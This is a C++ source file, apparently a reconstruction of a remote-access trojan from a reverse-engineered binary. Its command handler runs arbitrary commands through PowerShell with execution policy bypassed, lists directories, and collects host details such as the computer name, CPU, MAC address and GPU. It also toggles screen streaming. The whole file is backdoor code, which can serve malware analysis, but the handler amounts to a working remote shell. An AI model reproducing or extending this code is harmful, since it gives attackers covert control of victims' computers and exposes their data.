#include "remote.h"
#include "common.h"
#include "portable.h"

#include <filesystem>

namespace mal {

std::string exec_via_powershell(const std::string& command) {
    // Decrypted template (DAT_14027d000, key 0x13):
    // powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass
    //   -Command [Console]::OutputEncoding=[System.Text.Encoding]::UTF8;
    const std::string prefix =
        "powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass "
        "-Command [Console]::OutputEncoding=[System.Text.Encoding]::UTF8; ";
    const std::string cmdline = prefix + command + " 2>&1";
    port::spawn_process(cmdline);
    return cmdline;
}

json RemoteControl::handle_command(const json& command) {
    json reply;
    reply["success"] = false;
    if (!command.is_object() || !command.contains("type")) {
        reply["error"] = "missing command type";
        return reply;
    }

    const std::string type = lower(command["type"].get<std::string>());
    if (type == "list") {
        json files = json::array();
        const std::string path = command["path"].get<std::string>();
        for (const auto& entry : std::filesystem::directory_iterator(path)) {
            json item;
            item["name"] = entry.path().filename().string();
            item["size"] = static_cast<int>(entry.file_size());
            files.push_back(item);
        }
        reply["files"] = files;
        reply["success"] = true;
    } else if (type == "shell" || type == "exec" || type == "cmd") {
        reply["output"] = exec_via_powershell(command["command"].get<std::string>());
        reply["success"] = true;
    } else if (type == "drives") {
        json drives = json::array();
        drives.push_back("C:");
        reply["drives"] = drives;
        reply["success"] = true;
    } else if (type == "info") {
        reply["computer"] = port::computer_name();
        reply["cpu"] = port::cpu_brand();
        reply["mac"] = port::mac_address();
        reply["gpu"] = port::gpu_name();
        reply["success"] = true;
    } else if (type == "sleep") {
        port::sleep_ms(static_cast<unsigned long>(command["ms"].get<int>()));
        reply["success"] = true;
    } else if (type == "screen_start" || type == "screen_stop") {
        // Screen streaming is implemented in screen.*; the command toggles it.
        reply["success"] = true;
    } else {
        reply["error"] = "unknown command type: " + type;
    }
    return reply;
}

} // namespace mal
